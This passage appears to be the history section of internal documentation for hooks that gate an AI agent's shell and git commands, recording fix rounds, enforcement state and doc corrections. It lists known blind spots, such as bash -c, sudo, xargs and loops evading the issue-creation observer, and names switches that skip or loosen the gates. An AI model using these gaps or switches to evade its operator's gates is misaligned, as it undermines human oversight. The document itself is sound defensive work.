`untokenizable-segment-with-protected-board-shape`): those gates fail closed because an
unparseable wrapper around a dangerous shape is a real bypass vector *they* must not let through.
This module can never deny anything in this commit, so there is no bypass to close — an
untokenizable segment that still carries the textual shape of a `gh`/`gh_issue.sh` create
invocation is logged as `create-observer-ambiguous` (so the eventual false-positive audit can see
how often ambiguity would have been the deciding factor) but never treated as a reason to alter
the command's outcome.

**Detection blind spots (fix-round 2, finding 5) — named explicitly, since board-steward's 30-event
audit needs its denominator understood.** Executed and confirmed by the reviewer, 2026-09-21: each
of these yields ZERO observations even though the underlying create genuinely runs — `bash -c "gh
issue create ..."` (embedded in a string argument, never a literal argv token), `sudo gh issue
create ...` (`sudo` is not a stripped leading-invoker word — only `env`/`command` are), `xargs gh
issue create ...` (the real flag values arrive via a pipe on stdin, never as literal tokens in the
command string this hook receives), and a `for` loop whose body invokes `gh_issue.sh create`
(shell control-flow tokens can desync the segment splitter, and a loop-variable-interpolated flag
value is never resolved by this static, non-executing reader). Under-detection (a false negative)
is the safe direction for a pure observer that can never deny anything — the opposite (a false
positive) is what the 30-event audit actually screens for — but both matter to that audit's
denominator, which is why both are named rather than only the safe one.

**A `priority:` LABEL never satisfies the Priority FIELD requirement (fix-round 2, finding 6) —
deliberately, not by mistake.** This board's own dossier (`.claude/oversight/board-steward.md` §2)
rules fields are truth, not labels — a `priority:` label is a legacy, being-retired convention on
this board. A create carrying `--label "priority: P1"` and no `--priority` flag is therefore
flagged (`missing: ["priority"]`) on purpose; the audit must classify that class of create as
genuinely missing its Priority field.

**Enforcement is a SEPARATE, LATER commit, gated on real data** — this commit lands both layers as
pure observers; nothing here denies a creation for any reason. The plan's own bar: board-steward
audits a 30-event sample of what this observer *would* have denied; ≤3 false positives clears the
way for the enforcement commit (architect + devops-architect rule), >3 means the misclassified
label/priority-detection classes get fixed and a fresh 30-event sample is drawn. Until that
enforcement commit lands, `create-missing-triage` / `create-missing-triage-would-deny` /
`bare-issue-create` / `create-observer-ambiguous` are purely informational rows in
`~/.claude/.enforcement/log.jsonl`.

### From "Sibling entry points": the Workflow gate's incident record and enforcement note

These are three chunks of the `PreToolUse:Workflow` bullet, in order: the incident that followed the
sentence ending "...are blind to them."; the paragraph on why delegating to
`check_workflow_agent_purity.py` matters; and the closing sentence about enforcement.

Measured that day: one workflow ran 3,284 calls on `claude-fable-5-1` (2x Opus pricing) and
  exhausted an account mid-run; three others ran 531/370/72 calls on `claude-opus-5`; none passed
  `model:`. A memory entry already advised passing it and did not hold — the same "a prose-only
  rule on a Workflow script's largest agent population is the known weak shape in this runtime"
  argument that motivated `check_workflow_agent_purity.py`.

**That delegation is load-bearing, not a style choice.** The first version hand-rolled its own
  scanner and an Opus review measured it against the real scripts on disk: it denied BOTH,
  including `workflows/issue-wheel-triage.js`, which the nightly ISSUE WHEEL runs unattended — a
  100% false-deny rate on real work — while separately false-ALLOWING a nested schema property
  named `model`. Four defects, all already solved in the sibling. If the scanning needs to change,
  change it in `check_workflow_agent_purity.py` so both consumers get the fix;
  `hooks/tests/test_workflow_model_gate.py` pins every one of those shapes, and its
  `test_real_workflow_scripts_are_allowed` case runs the gate against whatever `.js` files
  actually live in `~/.claude/workflows/` so a regression fails loudly instead of silently
  re-blocking the wheel.

Note it does
  **not** get an observer-first shakedown period: enforcement is globally ON via `~/.claude/.enforce`,
  so it denies from the moment it lands.

### From "Fail-closed vs. fail-open": fix-round tags on the pathspec and `--rekey` items

- **`pathspec-env-set` in gate 3b (fix-round-4, R6-B2, GH #nnnn).** One of
  `GIT_LITERAL_PATHSPECS`/`GIT_GLOB_PATHSPECS`/`GIT_NOGLOB_PATHSPECS`/`GIT_ICASE_PATHSPECS` present
  in the hook's own process environment is refused outright and can never be cleared by recording
  a review, for the identical reason as `unresolvable-pathspec` above — with the var set, the hook
  cannot trust its own digest computation to mean the same thing the real `git commit` will do, so
  reviewing that digest would again mean reviewing a digest of the *wrong* content. See the
  `--rekey` subsection above for what this does and does not close: the check fires only when the
  variable is already present in the hook process's OWN inherited environment at the moment it
  runs — never anything set by the gated command itself (an inline prefix, an `export`, `env`, or
  `set -a`, whether typed before or in the same shell invocation as the `git commit`). Both `e21.py`
  (inline prefix) and `e2e/x4.py` (`export VAR=1; git commit ...` / `export VAR=1 && git commit
  ...`, one shell invocation) demonstrate live that the hook's own process never observes either
  shape — the PreToolUse hook runs as a separate process from the Bash tool's shell and only ever
  sees the environment it was launched with, not anything a gated command assigns, exports, or
  persists at run time. This is the #nnnn class in full, not a narrower "inline only" gap.

- **`rekey-root-digest-format-stale` in `record_review.py --rekey` (fix-round-4, R7-B1, GH #nnnn;
  not one of gate 3b's own reasons — this is `record_review.py`'s own refusal, but the same
  "no amount of recording clears this" shape).** A `--rekey` whose chain root carries no `dg=2`
  field refuses outright — the root's digest may have been computed under the pre-R6-B1 rendering,
  which cannot distinguish a single oddly-named reviewed entry from fabricated content, so no
  amount of re-attempting `--rekey` against that same root can ever clear it; the only path forward
  is a fresh `--pre-commit` review of the current content.
- **`rekey-lossy-material` in `record_review.py --rekey` (fix-round-3 BLOCKER B1, GH #nnnn; named
  here fix-round-8, same-text pass — a prior round-8 finding noted this reason was absent from
  both docs despite existing in code since round 3; also not one of gate 3b's own reasons, same
  "own refusal, same shape" note as above).** A `--rekey` whose reconstruction hit ANY of the four
  lossy/ambiguous conditions in the lossless-material check above (a read-truncated file, invalid
  UTF-8, the aggregate-size-or-readable-file-count cap, or an unreadable file) refuses outright,
  REGARDLESS of whether the reconstructed digest happens to match the prior one — a matching
  digest built from lossy material proves nothing, so re-attempting the identical `--rekey` call
  can never clear it either; the only path forward is a fresh `--pre-commit` review of the current
  content, same as `rekey-root-digest-format-stale` above.

### From "Enforcement-state mechanics": machine-state notes

The first fragment was a parenthetical at the end of step 3 of the precedence list; the second was
the paragraph that followed the list.

(Confirmed present on this
   machine: 0 bytes, present since Jul 1.)

**Current machine state (per `CLAUDE.md` §7's 2026-08-23 correction, reconfirmed live for this
document):** the global `~/.claude/.enforce` marker exists, so **enforcement is ON for every
repo on this machine**, unconditionally — per-project `.claude/.csa-enforce` opt-outs (or their
absence) never even get consulted, because step 3 short-circuits before step 4 runs. This
reversed an earlier "warn/log-only by default" rollout posture; the operator's ruling (recorded
on #nnnn) is that the marker stays, because the unattended oversight wheel's safety model
requires live gates, and the token-cost complaint is answered by *proportional* review (the
risk-tier ladder — see `review-ladder.md`) rather than by removing gates.

### From "The decision log": where the sample rows came from

Two real lines from this machine's live log (2026-08-30), from a **test-suite invocation
exercising the gate** (its own `repo` field, kept visible below rather than trimmed out, shows a
pytest tmp path — this is `check_safety_core_parity`'s / `gh_issue_close_gate`'s own test suite
setting `CSA_ENFORCE=1` inline against a throwaway repo, not a production denial; no genuine
non-test `gh_issue_close_gate` denial exists in this machine's live log as of this writing —
verified: `grep '"decision": "deny"' .enforcement/log.jsonl | grep '"hook": "gh_issue_close_gate"' | grep -v pytest-of` returns nothing), showing gate 5 actually denying under enforcement:

### Where the code and `CLAUDE.md` agree / diverge (2026-08-30 to 2026-09-20)

Verified 2026-08-30 (`git diff --stat CLAUDE.md` shows no working-tree changes — the file is
clean at its committed HEAD): as of that date the live `CLAUDE.md` §7 text and the live
`pretooluse_bash.py` dispatcher docstring described the **same** eight-gate order, including gate
3c and the seven-blocking-gates count.

**Known drift as of 2026-09-13 (gate 1c added, #nnnn):** `pretooluse_bash.py`'s own dispatcher
docstring and this page were updated in the same change that added gate 1c
(`block_gcloud_identity`); `~/.claude/CLAUDE.md` §7's prose (a separate runtime file, out of this
change's own assigned scope) still describes the pre-1c eight/seven-gate counts as of this
writing and needs its own follow-up edit to stay current — flagged here rather than silently
left stale.

**Known drift as of 2026-09-20 (`issue_create_observer` added, #nnnn):**
`pretooluse_bash.py`'s own dispatcher docstring and this page were updated in the same change that
wired in `issue_create_observer` (see its own section above, between Gate 6 and "Fail-closed vs.
fail-open"); `~/.claude/CLAUDE.md` §7's gate-count prose (a separate runtime file, out of this
change's own assigned scope — CLAUDE.md is a serialized file this session was directed not to
edit) does not mention this observer at all and needs its own follow-up edit — the exact addition
is one sentence: *"A separate, unconditional, never-blocking observer (`issue_create_observer`,
#nnnn) also runs on every Bash command, logging issue-creation quality signals
without ever affecting any gate's allow/deny outcome."* (fix-round 1, finding 7: CLAUDE.md §7
itself counts ELEVEN gates in this chain, ten of which can block — "the ten gates'" would have
been wrong on arrival; "any gate's" is correct regardless of how that count moves later.) Flagged
here rather than silently left stale, matching the 2026-09-13 precedent immediately above.

### Re-verification, 2026-10-13

Re-checked against `hooks/pretooluse_bash.py` for the restructure that produced this page's current
layout. `resolve_block()` runs the issue-creation observer first, then gates 1, 1b, 1c, 2, 3, 3b,
3c, 4, 5, 5b and 6 in that order: eleven gates, ten of which can block. The contract's gate
paragraph (`CLAUDE.md` §7; text in `knowledge/contract/07_git_discipline_hard_enforced.md`) states the same eleven/ten count. It still does not mention
`issue_create_observer`, so the one-sentence addition quoted in the 2026-09-20 note above is still
outstanding. Line-number citations in the sections above were replaced with symbol names, because
the `pretooluse_bash.py` citations had all drifted as the file grew. (`hooks/doc_citation_check.py`
reports only citations that no longer resolve: a missing file, a line past the end of the file, or a
blank target. Its header advises preferring a symbol to a line number; it does not enforce that.)

A review pass the same day corrected the rule's scope (a command reaches the dispatcher only through
`bash_gate.sh`, and only if it matches one of that shim's patterns), moved the remaining fix-round
narratives into this History, and added to the fail-closed list the dispatcher's parse-error branch,
gate 1c's `run-path-too-ambiguous` and truncated-scan cases, and gate 5b's untokenizable segments.
Each was checked against the code.

### Statements corrected in place during the 2026-10-13 restructure

Each statement below was replaced in the sections above because it no longer matched the code.

> `bash_gate.sh` is a cheap shell fast-path: a Bash command that mentions neither `git` nor
>   `gh issue close` costs essentially nothing — the Python dispatcher isn't even spawned.

The fast-path was described as matching only `git` and `gh issue close`; it has since gained
`gcloud`, the inline escape-variable name, `gh issue create` and the protected-board arms. The old
text also did not say that `CSA_DISABLE_HOOKS=1` skips the shim.

> with two narrow arms — `*gh*issue*create*` and
> `*gh_issue.sh*create*` — mirroring

The observer section named two fast-path arms; the second was removed as unreachable (shellcheck
SC2221/SC2222) with the matched set unchanged.

> `~/.claude/hooks/pretooluse_bash.py` (dispatcher) plus the gate modules it imports:
> `block_branch_ops.py`, `block_unscoped_commit.py`, `check_staged_scope.py`,
> `precommit_review_gate.py`, `file_claims.py`, `gh_issue_close_gate.py`, `churn_tracker.py`, and
> the shared library `_lib.py`.

The module list stopped at the original seven gate modules and omitted gates 1b, 1c and 5b and the
issue-creation observer.

> `pretooluse_bash.py` is the single `PreToolUse:Bash` hook that intercepts every Bash tool call
> before it runs and mechanically blocks (or, in log-only mode, just logs) the git operations this
> runtime has decided are reserved for the human operator or must satisfy specific preconditions
> first. It replaced three separately-spawned bash guards with one Python dispatcher that reads
> the hook event once and runs each gate's pure decision function in a fixed order — cutting the

The problem statement called `pretooluse_bash.py` the single `PreToolUse:Bash` hook that intercepts
every Bash tool call. The registered hook is the `bash_gate.sh` shim, which starts the dispatcher
only for a command that matches one of its patterns (and not at all under `CSA_DISABLE_HOOKS=1`).
The statement also limited the gates to git operations, which no longer describes gates 1c, 5 and
5b.

> (`_sweep_decide()`, default `MAX_FILES=30`, `MAX_TOP_DIRS=4`,
>   `check_staged_scope.py:106-110`, `324-359`)

The module-level constants are named `DEFAULT_MAX_FILES` and `DEFAULT_MAX_TOP_DIRS`. The old text
used the shorthand from the module's comments, and its line citations had drifted.

**Not quoted.** The `repo` field of the two sample rows in "The decision log" showed the author's
account name inside a pytest temporary path. It now reads `pytest-of-user`; nothing else in the rows
changed.

> **Escape hatch (this gate and gate 2 only):**

Gate 1's escape-hatch lead-in named only gates 1 and 2; gates 1b and 1c reuse the same variable.

> Reached only when gates 1–5 did **not** block.

Gate 6 is reached only when no earlier gate blocked, which includes gate 5b.

**Not quoted.** The Gate 5b sentence that named the protected board by its project number, title and
node id was replaced with a generic description. The identifiers were removed from this page; the
registry described in the Gate 5b section still holds them.

> gates 3/3b/3c/4/5 have no escape hatch at all, only their own
> per-gate rollback env vars (`CSA_NO_REQUIRE_PATHSPEC`, `CSA_NO_PRECOMMIT_REVIEW`,
> `CSA_NO_DIRTY_CONFIG_GATE`, `CSA_NO_COMMIT_MUTEX` respectively)

The escape-hatch sentence left out gate 5b and implied gate 5 had a rollback variable of its own.

</details>
